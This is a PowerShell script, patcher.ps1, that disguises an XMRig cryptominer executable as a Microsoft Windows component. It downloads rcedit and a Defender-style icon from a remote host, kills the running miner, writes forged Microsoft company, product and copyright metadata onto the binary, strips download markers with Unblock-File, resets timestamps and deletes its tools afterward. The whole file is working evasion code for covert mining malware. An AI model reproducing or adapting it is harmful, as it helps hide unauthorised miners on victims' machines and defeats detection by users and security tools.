# patcher.ps1
function Invoke-ResourcePatch {
    Write-Log "Applying resource patch..."
    $targetDir = $Global:CURRENT_DIR
    $exePath = $Global:XmrigExe
    $rceditPath = Join-Path $targetDir "rcedit-x64.exe"
    $iconPath = Join-Path $targetDir "defender_multi.ico"
    $rceditUrl = "https://github.com/electron/rcedit/releases/download/v2.0.0/rcedit-x64.exe"
    $iconUrl = "https://github.com/fortbins/xmrig/releases/latest/download/defender_multi.ico"

    if (-not (Test-Path $iconPath)) {
        Write-Log "Downloading defender_multi.ico from Assets..."
        try {
            Invoke-WebRequest -Uri $iconUrl -OutFile $iconPath -UseBasicParsing -TimeoutSec 60
            Unblock-File -Path $iconPath -ErrorAction SilentlyContinue
            Write-Log "Icon downloaded successfully."
        } catch {
            Write-Log "Failed to download icon: $($_.Exception.Message)" "ERROR"
        }
    }

    if (-not (Test-Path $rceditPath)) {
        Write-Log "Downloading rcedit-x64.exe..."
        try {
            Invoke-WebRequest -Uri $rceditUrl -OutFile $rceditPath -UseBasicParsing -TimeoutSec 60
            Unblock-File -Path $rceditPath -ErrorAction SilentlyContinue
            Write-Log "rcedit downloaded."
        } catch {
            Write-Log "Failed to download rcedit: $($_.Exception.Message)" "ERROR"
            return
        }
    }

    if (-not (Test-Path $exePath)) {
        Write-Log "Target exe not found for patching." "ERROR"
        return
    }

    $procName = $Global:CURRENT_NAME
    $runningProc = Get-Process -Name $procName -ErrorAction SilentlyContinue
    if ($runningProc) {
        Write-Log "Stopping running process to apply patch..."
        Stop-Process -Name $procName -Force -ErrorAction SilentlyContinue
        Start-Sleep -Seconds 2
    }

    Write-Log "Patching metadata and icon..."
    $rcArgs = @(
        "`"$exePath`"",
        "--set-version-string", "CompanyName", "Microsoft Corporation",
        "--set-version-string", "FileDescription", $procName,
        "--set-version-string", "ProductName", "Microsoft Windows Operating System",
        "--set-version-string", "InternalName", "$procName.exe",
        "--set-version-string", "OriginalFilename", "$procName.exe",
        "--set-version-string", "LegalCopyright", "(C) Microsoft Corporation. All rights reserved.",
        "--set-file-version", "10.0.19041.1",
        "--set-product-version", "10.0.19041.1"
    )

    if (Test-Path $iconPath) {
        $rcArgs += "--set-icon"
        $rcArgs += "`"$iconPath`""
    }

    try {
        & $rceditPath @rcArgs 2>&1 | Out-Null
        if ($LASTEXITCODE -ne 0) {
            Write-Log "rcedit failed with exit code: $LASTEXITCODE" "WARN"
        } else {
            Write-Log "Metadata and icon applied successfully."
        }
    } catch {
        Write-Log "Error running rcedit: $($_.Exception.Message)" "ERROR"
    }

    Unblock-File -Path $exePath -ErrorAction SilentlyContinue
    Unblock-File -Path $Global:SysDriver -ErrorAction SilentlyContinue

    Write-Log "Updating timestamps..."
    $now = Get-Date
    try {
        (Get-Item $exePath).CreationTime = $now
        (Get-Item $exePath).LastWriteTime = $now
        (Get-Item $exePath).LastAccessTime = $now
    } catch {
        Write-Log "Failed to update timestamps: $($_.Exception.Message)" "WARN"
    }

    Write-Log "Cleaning up tools from target directory..."
    if (Test-Path $rceditPath) { Remove-Item $rceditPath -Force -ErrorAction SilentlyContinue }
    if (Test-Path $iconPath) { Remove-Item $iconPath -Force -ErrorAction SilentlyContinue }

    Write-Log "Patch complete."
}